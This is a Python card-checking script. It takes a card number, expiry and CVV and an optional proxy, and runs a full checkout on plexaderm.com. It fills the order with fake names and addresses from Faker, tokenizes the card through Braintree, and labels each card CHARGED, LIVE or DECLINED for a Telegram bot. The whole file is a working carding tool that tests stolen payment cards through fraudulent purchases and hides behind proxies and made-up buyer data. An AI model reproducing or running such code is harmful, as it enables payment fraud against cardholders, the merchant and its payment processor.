import requests
import json
import base64
import random
import string
import re
import sys
import uuid
from faker import Faker
from bs4 import BeautifulSoup
import warnings

warnings.filterwarnings('ignore')

fake = Faker()

# --- Fake Data Generators ---
def random_name(): return fake.first_name(), fake.last_name()
def random_email(): return fake.email()
def random_phone(): return fake.phone_number()[:10]
def random_address(): return fake.street_address()
def random_city(): return fake.city()
def random_zip(): return fake.postcode()[:5]
def random_hex(length=32): return ''.join(random.choices('0123456789abcdef', k=length))
def random_guid(): return f"{random_hex(8)}-{random_hex(4)}-{random_hex(4)}-{random_hex(4)}-{random_hex(12)}"

def get_card_type(card_number):
    first_four = card_number[:4]
    first_two = card_number[:2]
    first_one = card_number[0]
    if first_two in ['34', '37']: return 'American Express'
    if 51 <= int(first_two) <= 55 or 2221 <= int(first_four) <= 2720: return 'Mastercard'
    if first_one == '4': return 'Visa'
    if first_four == '6011' or first_two == '65' or 644 <= int(first_four[:3]) <= 649: return 'Discover'
    return 'Visa'

# --- Braintree Response Analyzer ---
def analyze_braintree_response(raw_msg):
    m = raw_msg.upper()
    
    if any(x in m for x in ["SUCCESS", "THANK YOU", "APPROVED", "ORDER_CONFIRMATION", "TRANSACTION COMPLETE"]):
        return "CHARGED", "Transaction Successful!"
    
    if "INSUFFICIENT FUNDS" in m or "2001" in m:
        return "LIVE", "Insufficient Funds"
    if "CVV" in m or "SECURITY CODE" in m or "2000" in m or "DOES NOT MATCH" in m:
        return "LIVE", "CVV Mismatch / Wrong CVV"
    if "AVS" in m or "ADDRESS" in m or "POSTAL CODE" in m:
        return "LIVE", "AVS Mismatch (Address / Zip)"
    if "DECLINED" in m:
        if "DO NOT HONOR" in m: return "DECLINED", "Do Not Honor"
        if "LIMIT EXCEEDED" in m: return "DECLINED", "Limit Exceeded"
        if "PROCESSOR_DECLINED" in m: return "DECLINED", "Processor Declined"
        return "DECLINED", "Transaction Declined"
    if "EXPIRED" in m:
        return "DECLINED", "Expired Card"
    if "PICKUP" in m:
        return "DECLINED", "Pickup Card (Stolen/Lost)"
    if "GATEWAY REJECTED" in m or "FRAUD" in m:
        return "ERROR", "Gateway Rejected (Risk/Fraud)"
    
    return "DECLINED", raw_msg

# --- Braintree Tokenization ---
def get_braintree_token(session, order_id):
    headers = {
        'authority': 'plexaderm.com',
        'accept': '*/*',
        'referer': 'https://plexaderm.com/checkout/plexaderm/step4',
        'x-requested-with': 'XMLHttpRequest',
        'user-agent': session.headers['User-Agent']
    }
    params = {'orderId': order_id}
    try:
        resp = session.get('https://plexaderm.com/data/GetBraintreeClientToken', params=params, headers=headers, timeout=15)
        data = resp.json()
        encoded_token = data.get('token')
        if encoded_token:
            decoded_token = base64.b64decode(encoded_token).decode('utf-8')
            token_data = json.loads(decoded_token)
            return token_data.get('authorizationFingerprint')
    except:
        pass
    return None

def tokenize_card(session, auth_fingerprint, card_number, exp_month, exp_year, cvv):
    headers = {
        'authority': 'payments.braintree-api.com',
        'accept': '*/*',
        'authorization': f'Bearer {auth_fingerprint}',
        'braintree-version': '2018-05-10',
        'content-type': 'application/json',
        'origin': 'https://assets.braintreegateway.com',
        'referer': 'https://assets.braintreegateway.com/',
        'user-agent': session.headers['User-Agent']
    }
    payload = {
        "clientSdkMetadata": {"source": "client", "integration": "dropin2", "sessionId": random_guid()},
        "query": "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token } }",
        "variables": {
            "input": {
                "creditCard": {
                    "number": card_number,
                    "expirationMonth": exp_month,
                    "expirationYear": exp_year,
                    "cvv": cvv
                },
                "options": {"validate": False}
            }
        },
        "operationName": "TokenizeCreditCard"
    }
    try:
        resp = session.post('https://payments.braintree-api.com/graphql', headers=headers, json=payload, timeout=15)
        return resp.json()
    except:
        return {}

# --- Extractors ---
def extract_error_from_html(html):
    msg = None
    match = re.search(r'JDialog\(\s*[\'"]([^\'"]+)[\'"]', html)
    if match: msg = match.group(1)
    if not msg:
        match = re.search(r'<div class="errorMessage">(.*?)</div>', html, re.DOTALL)
        if match: msg = match.group(1).strip()
    if not msg:
        match = re.search(r'<input type="hidden" id="OrderValidationResult" value="([^"]+)"', html)
        if match: msg = match.group(1)
    return msg if msg else "Transaction Declined"

# --- Main Execution for API ---
def main():
    if len(sys.argv) < 2:
        print(json.dumps({"status": "ERROR", "msg": "No CC provided"}))
        sys.exit(1)

    card_input = sys.argv[1]
    proxy = sys.argv[2] if len(sys.argv) > 2 else None

    card_parts = card_input.split('|')
    if len(card_parts) != 4:
        print(json.dumps({"status": "ERROR", "msg": "Invalid format"}))
        return

    card_number, exp_month, exp_year, cvv = card_parts
    exp_month = exp_month.zfill(2)
    exp_year_full = exp_year if len(exp_year) == 4 else f"20{exp_year}"
    card_type = get_card_type(card_number)

    session = requests.Session()
    if proxy:
        if len(proxy.split(':')) == 4:
            p = proxy.split(':')
            proxy_str = f"http://{p[2]}:{p[3]}@{p[0]}:{p[1]}"
        else:
            proxy_str = f"http://{proxy}"
        session.proxies = {"http": proxy_str, "https": proxy_str}

    session.headers.update({
        'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        'Accept-Language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7'
    })

    try:
        # Step 0: Get mvisit cookie
        try:
            resp = session.get('https://www.plexaderm.com/', timeout=15)
        except:
            pass
        mvisit = session.cookies.get('mvisit')
        if not mvisit:
            mvisit = str(random.randint(10**15, 10**16-1))

        # Step 1: Add to Cart
        cart_headers = {
            'authority': 'www.plexaderm.com',
            'accept': '*/*',
            'content-type': 'application/json',
            'origin': 'https://www.plexaderm.com',
            'referer': 'https://www.plexaderm.com/',
            'user-agent': session.headers['User-Agent']
        }
        cart_data = {'items': [{'productId': 154562, 'quantity': 1}], 'withCartReset': False}
        
        order_id = None
        try:
            cart_resp = session.post('https://www.plexaderm.com/api/cart/add', headers=cart_headers, json=cart_data, timeout=15)
            if cart_resp.status_code == 200:
                order_id = cart_resp.json().get('orderNumber')
        except:
            pass

        # Step 2: Extract Form Data
        step1_url = f'https://plexaderm.com/checkout/plexaderm/step1?m={mvisit}'
        step1_resp = session.get(step1_url, timeout=15)
        soup = BeautifulSoup(step1_resp.text, 'html.parser')

        form_data = {}
        for inp in soup.find_all('input', type='hidden'):
            if inp.get('name') and inp.get('value'):
                form_data[inp['name']] = inp['value']

        # CORE LOGIC: Parse Cart Offers
        current_cart_match = re.search(r'var ___currentCart = (\[.*?\]);', step1_resp.text, re.DOTALL)
        if current_cart_match:
            try:
                current_cart = json.loads(current_cart_match.group(1))
                for idx, item in enumerate(current_cart):
                    form_data[f'CartOffers[{idx}].OfferId'] = str(item['offerId'])
                    form_data[f'CartOffers[{idx}].OfferName'] = item['offerName']
                    form_data[f'CartOffers[{idx}].Quantity'] = str(item['quantity'])
            except:
                pass

        # CORE LOGIC: Parse Page Offers
        page_offers_match = re.search(r'var ___pageOffers = (\[.*?\]);', step1_resp.text, re.DOTALL)
        if page_offers_match:
            try:
                page_offers = json.loads(page_offers_match.group(1))
                for idx, item in enumerate(page_offers):
                    form_data[f'PageOffers[{idx}].OfferId'] = str(item['offerId'])
                    form_data[f'PageOffers[{idx}].OfferName'] = item['name']
                    form_data[f'PageOffers[{idx}].Quantity'] = '0'
            except:
                pass

        # Fill Static Core logic Data
        form_data['ContainsCreditCard'] = 'True'
        form_data['ContainsShippingData'] = 'True'
        form_data['ContainsBillingData'] = 'True'
        form_data['ContainsPromoCode'] = 'True'
        form_data['AutoDetectCreditCardType'] = 'True'
        form_data['HasFinalCheckoutButton'] = 'True'
        form_data['ContainsGift'] = 'False'
        form_data['ContainsAdditionalData'] = 'False'
        form_data['ContainsGiftCard'] = 'False'
        form_data['IsEmailConfirmationRequired'] = 'False'
        form_data['IsHidePayPalForMultiPay'] = 'False'
        form_data['ShowCheckoutConfirm'] = 'False'
        form_data['PaymentMethod'] = 'card'
        form_data['MailingListAgreement'] = 'true'
        form_data['SmsListAgreement'] = 'false'
        form_data['PromoCode'] = ''
        form_data['IsZipMismatchConfirmed'] = 'true'

        first_name, last_name = random_name()
        email = random_email()
        phone = random_phone()
        address = random_address()
        city = random_city()
        zip_code = random_zip()

        form_data['ShippingFirstName'] = first_name
        form_data['ShippingLastName'] = last_name
        form_data['ShippingEmail'] = email
        form_data['ShippingPhone'] = phone
        form_data['ShippingAddress1'] = address
        form_data['ShippingAddress2'] = ''
        form_data['ShippingZip'] = zip_code
        form_data['ShippingCity'] = city
        form_data['ShippingStateId'] = '34'
        form_data['ShippingCountryId'] = '1'

        form_data['BillingSameAsShipping'] = 'true'
        form_data['BillingFirstName'] = first_name
        form_data['BillingLastName'] = last_name
        form_data['BillingEmail'] = email
        form_data['BillingPhone'] = phone
        form_data['BillingAddress1'] = address
        form_data['BillingAddress2'] = ''
        form_data['BillingZip'] = zip_code
        form_data['BillingCity'] = city
        form_data['BillingStateId'] = '34'
        form_data['BillingCountryId'] = '1'

        if not order_id:
            order_id_match = re.search(r'var ___orderId = "(\d+)"', step1_resp.text)
            if order_id_match:
                order_id = order_id_match.group(1)
            else:
                order_id = str(random.randint(10**7, 10**8-1))

        # Step 3: Braintree Tokenization
        auth_fingerprint = get_braintree_token(session, order_id)
        if not auth_fingerprint:
            print(json.dumps({"status": "ERROR", "msg": "Unable to get Braintree token"}))
            return

        tokenize_result = tokenize_card(session, auth_fingerprint, card_number, exp_month, exp_year_full, cvv)
        payment_token = tokenize_result.get('data', {}).get('tokenizeCreditCard', {}).get('token')
        if not payment_token:
            print(json.dumps({"status": "ERROR", "msg": "Tokenization failed"}))
            return

        form_data['Token'] = payment_token
        form_data['CreditCardNumber'] = ''
        form_data['CreditCardMonth'] = exp_month
        form_data['CreditCardYear'] = exp_year_full
        form_data['CreditCardSecurityCode'] = ''
        form_data['CreditCardBin'] = card_number[:6]
        form_data['CardType'] = card_type

        # Step 4: Step 2 Navigation
        try:
            session.get(f'https://plexaderm.com/checkout/plexaderm/step2?un=1&m={mvisit}', timeout=15)
        except:
            pass

        # Step 5: Final Checkout Request
        step4_url = f'https://plexaderm.com/checkout/plexaderm/step4?m={mvisit}'
        
        post_data = {}
        for key, value in form_data.items():
            if isinstance(value, list):
                for idx, v in enumerate(value):
                    post_data[f"{key}[{idx}]"] = v
            else:
                post_data[key] = value

        checkout_headers = {
            'authority': 'plexaderm.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://plexaderm.com',
            'referer': step1_url,
            'user-agent': session.headers['User-Agent']
        }

        checkout_resp = session.post(step4_url, headers=checkout_headers, data=post_data, timeout=30, allow_redirects=True)

        # Extraction and Output
        raw_message = extract_error_from_html(checkout_resp.text)
        status, clean_msg = analyze_braintree_response(raw_message)

        # Output exact JSON for telegram bot
        print(json.dumps({"status": status, "msg": clean_msg}))

    except Exception as e:
        print(json.dumps({"status": "ERROR", "msg": f"Script Error: {str(e)}"}))

if __name__ == "__main__":
    main()
